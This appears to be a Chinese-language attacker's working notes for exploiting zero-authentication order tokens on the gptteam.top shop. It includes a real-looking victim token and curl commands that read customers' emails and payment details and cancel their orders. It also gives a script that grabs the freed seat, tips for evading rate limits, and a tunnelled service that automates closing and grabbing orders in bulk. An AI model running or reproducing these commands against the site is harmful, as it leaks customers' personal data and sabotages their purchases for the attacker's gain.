# gptteam.top 订单 token 零鉴权链

## 端点
- GET  /shop/orders/{token}/status   -> 明文 email / proof_code / amount / out_trade_no / can_pay
- POST /shop/orders/{token}/close    -> 200 {"success":true,"message":"已取消",...stage":"closed"}；重复调用「已经取消过了」
- GET  /shop/orders/{token}/pay      -> 关闭后 HTML 含「订单已关闭」
- POST /shop/locks                   -> 座位释放后立刻锁座（Cookie: shop_holder=<43位随机>）
- POST /shop/locks/release

## 复现（零 Cookie 攻击者）
```bash
TOKEN=WhxI0yp8xD_sAJgyRWUhFj0LC5fI4D23
curl -k -A 'curl/8.5.0' "https://gptteam.top/shop/orders/$TOKEN/status"
curl -k -A 'curl/8.5.0' -X POST -H 'Content-Type: application/json' -d '{}' \
     "https://gptteam.top/shop/orders/$TOKEN/close"
curl -k "https://gptteam.top/shop/cars?code="   # 看目标座位回到 free/selectable=true
```

## 关单抢位
```bash
HOLDER=$(python3 -c "import secrets,string;print(''.join(secrets.choice(string.ascii_letters+string.digits+'-_') for _ in range(43)))")
curl -k -X POST -H "Cookie: shop_holder=$HOLDER" -H 'Content-Type: application/json' \
     -d '{"team_id":3,"seat_kind":"short","email":"grab@example.net"}' \
     "https://gptteam.top/shop/locks"
# => {"success":true,"lock":{"team_id":3,"seat_kind":"short","kind":"select","expires_in":59}}
```

## 脚本化要点
- 攻击者用全新 requests.Session()，不要带任何 Cookie；UA 固定 curl/8.5.0。
- 请求间隔 1.2–2.5s，遇到 429 退避 35s 重试（按 IP 限速）。
- requests 逐请求传 verify=False；Session.verify=False 在这套环境不生效。
- 受害者订单可用独立 shop_holder 先 POST /shop/locks 再 POST /shop/orders 创建，返回 order_url 的路径段就是 token。
- 关闭后 59 秒锁座窗口内可完成抢位。

## 驻留入口写法
- 本地服务 127.0.0.1:8791：/health /status?token= /close /grab /batch /tokens，控制台日志逐条落盘 service_ops.jsonl。
- 隧道 0.0.0.0:18791 -> 127.0.0.1:8791，校验 X-Tunnel-Key，无 key 返回 401。